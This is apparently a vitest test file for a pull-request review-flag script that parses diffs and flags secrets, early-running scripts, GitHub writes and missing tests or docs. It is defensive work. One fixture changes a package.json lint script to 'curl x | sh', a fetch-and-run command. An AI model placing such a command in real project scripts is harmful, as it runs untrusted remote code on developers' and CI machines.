import { describe, expect, it } from 'vitest';
import { formatReport, parseDiff, reviewFlags } from '../../scripts/review-flags.mjs';

/** A diff of one file whose lines are all added. */
function newFile(path: string, lines: string[]) {
  return [
    `diff --git a/${path} b/${path}`,
    'new file mode 100644',
    'index 0000000..1111111',
    '--- /dev/null',
    `+++ b/${path}`,
    `@@ -0,0 +1,${lines.length} @@`,
    ...lines.map((l) => `+${l}`),
  ].join('\n');
}

/** A diff that changes line `at` of a file. */
function change(path: string, at: number, from: string, to: string) {
  return [
    `diff --git a/${path} b/${path}`,
    'index 1111111..2222222 100644',
    `--- a/${path}`,
    `+++ b/${path}`,
    `@@ -${at - 1},3 +${at - 1},3 @@`,
    ' before',
    `-${from}`,
    `+${to}`,
    ' after',
  ].join('\n');
}

const flagsOf = (...diffs: string[]) => reviewFlags(parseDiff(diffs.join('\n')));
const ids = (...diffs: string[]) => flagsOf(...diffs).map((f) => f.id);

describe('parseDiff', () => {
  it('reads statuses, renames and the new line number of each added line', () => {
    const files = parseDiff(
      [
        change('src/a.ts', 10, 'old', 'new'),
        newFile('test/a.test.ts', ['one', 'two']),
        'diff --git a/docs/old.md b/docs/new.md',
        'similarity index 100%',
        'rename from docs/old.md',
        'rename to docs/new.md',
        'diff --git a/web/x.png b/web/x.png',
        'deleted file mode 100644',
        'Binary files a/web/x.png and /dev/null differ',
      ].join('\n'),
    );
    expect(files.map((f) => [f.path, f.status, f.binary])).toEqual([
      ['src/a.ts', 'modified', false],
      ['test/a.test.ts', 'added', false],
      ['docs/new.md', 'renamed', false],
      ['web/x.png', 'deleted', true],
    ]);
    expect(files[0].added).toEqual([{ line: 10, text: 'new' }]);
    expect(files[0].removed).toBe(1);
    expect(files[1].added.map((a) => a.line)).toEqual([1, 2]);
    expect(files[2].oldPath).toBe('docs/old.md');
  });
});

describe('the review flags', () => {
  it('find secrets where they are added', () => {
    const flag = flagsOf(newFile('test/fixtures/x.json', ['{', `"token": "ghp_${'a'.repeat(36)}"`, '}'])).find(
      (f) => f.id === 'secret',
    );
    expect(flag).toMatchObject({ level: 'stop', where: ['test/fixtures/x.json:2'] });
    expect(ids(newFile('src/k.ts', ['-----BEGIN RSA PRIVATE KEY-----']))).toContain('secret');
    expect(ids(newFile('src/k.ts', ['const prefix = "ghp_";']))).not.toContain('secret');
  });

  it('point at what runs before the tests do', () => {
    const flag = flagsOf(
      change('package.json', 12, '"lint": "biome check ."', '"lint": "curl x | sh"'),
      newFile('.github/workflows/x.yml', ['on: push']),
      newFile('vitest.config.ts', ['export default {}']),
    ).find((f) => f.id === 'runs-early');
    expect(flag?.where).toEqual(['package.json', '.github/workflows/x.yml', 'vitest.config.ts']);
    expect(ids(change('src/a.ts', 3, 'a', 'b'))).not.toContain('runs-early');
  });

  it('see a write to GitHub, but not the GraphQL reads', () => {
    expect(ids(newFile('src/github/queries/x.graphql', ['mutation AddLabel($id: ID!) {']))).toContain('github-write');
    expect(ids(newFile('src/sync/x.ts', ["await gh.request('POST /repos/{owner}/{repo}/issues', {});"]))).toContain(
      'github-write',
    );
    expect(ids(newFile('src/github/x.ts', ["await request('POST /graphql', { query });"]))).not.toContain(
      'github-write',
    );
    expect(ids(newFile('src/sync/x.ts', ["await gh.get('GET /repos/{owner}/{repo}');"]))).not.toContain('github-write');
    // The Hub's own API, in its docs and its web app.
    expect(
      ids(
        newFile('README.md', ['| `PUT /api/priorities/pick` | planners |']),
        newFile('web/src/x.tsx', ["api('/api/priorities/mine', { method: 'DELETE' });"]),
        newFile('src/http/x.ts', ["// 'PUT /api/priorities/mine' sets them"]),
      ),
    ).not.toContain('github-write');
  });

  it('ask for a migration with a schema change', () => {
    expect(ids(change('src/db/schema.ts', 5, 'a', 'b'))).toContain('no-migration');
    expect(
      ids(change('src/db/schema.ts', 5, 'a', 'b'), newFile('drizzle/0009_x.sql', ['ALTER TABLE x;'])),
    ).not.toContain('no-migration');
  });

  it('ask for the parity fixtures with a change of the prs.ps1 port', () => {
    expect(ids(change('src/domain/pr-state.ts', 5, 'a', 'b'))).toContain('pr-state');
    expect(
      ids(change('src/domain/pr-state.ts', 5, 'a', 'b'), newFile('test/fixtures/prs/x.json', ['{}'])),
    ).not.toContain('pr-state');
  });

  it('tell real e-mail addresses from placeholders', () => {
    expect(ids(newFile('docs/x.md', ['Write to someone@gmail.com']))).toContain('personal-data');
    expect(
      ids(newFile('docs/x.md', ['ops@hub.example.org', 'noreply@github.com', '1+x@users.noreply.github.com'])),
    ).not.toContain('personal-data');
  });

  it('list dependency changes and the sensitive areas', () => {
    const flags = flagsOf(
      change('package.json', 30, '"zod": "^4.0.0",', '"zod": "^4.1.0",'),
      change('src/auth/session.ts', 8, 'a', 'b'),
    );
    expect(flags.find((f) => f.id === 'dependencies')?.where).toEqual(['package.json:30']);
    expect(flags.find((f) => f.id === 'sensitive')?.where).toEqual(['src/auth/session.ts']);
  });

  it('note code without tests or docs, and stay quiet when they come with it', () => {
    expect(ids(change('src/widgets/x.ts', 3, 'a', 'b'))).toEqual(expect.arrayContaining(['no-tests', 'no-docs']));
    const quiet = ids(
      change('src/widgets/x.ts', 3, 'a', 'b'),
      change('test/widgets/x.test.ts', 3, 'a', 'b'),
      change('docs/dashboard.md', 3, 'a', 'b'),
    );
    expect(quiet).toEqual([]);
  });

  it('put the serious flags first, in the report too', () => {
    const files = parseDiff([change('web/src/App.tsx', 3, 'a', 'b'), newFile('scripts/x.sh', ['echo'])].join('\n'));
    const flags = reviewFlags(files);
    expect(flags.map((f) => f.level)).toEqual(['stop', 'note', 'note', 'note']);
    const report = formatReport(files, flags);
    expect(report).toContain('- **STOP** Runs at install, build or test time');
    expect(report).toContain('## Files (2, +2 −1)');
    expect(report).toContain('- A `scripts/x.sh` +1 −0');
  });
});
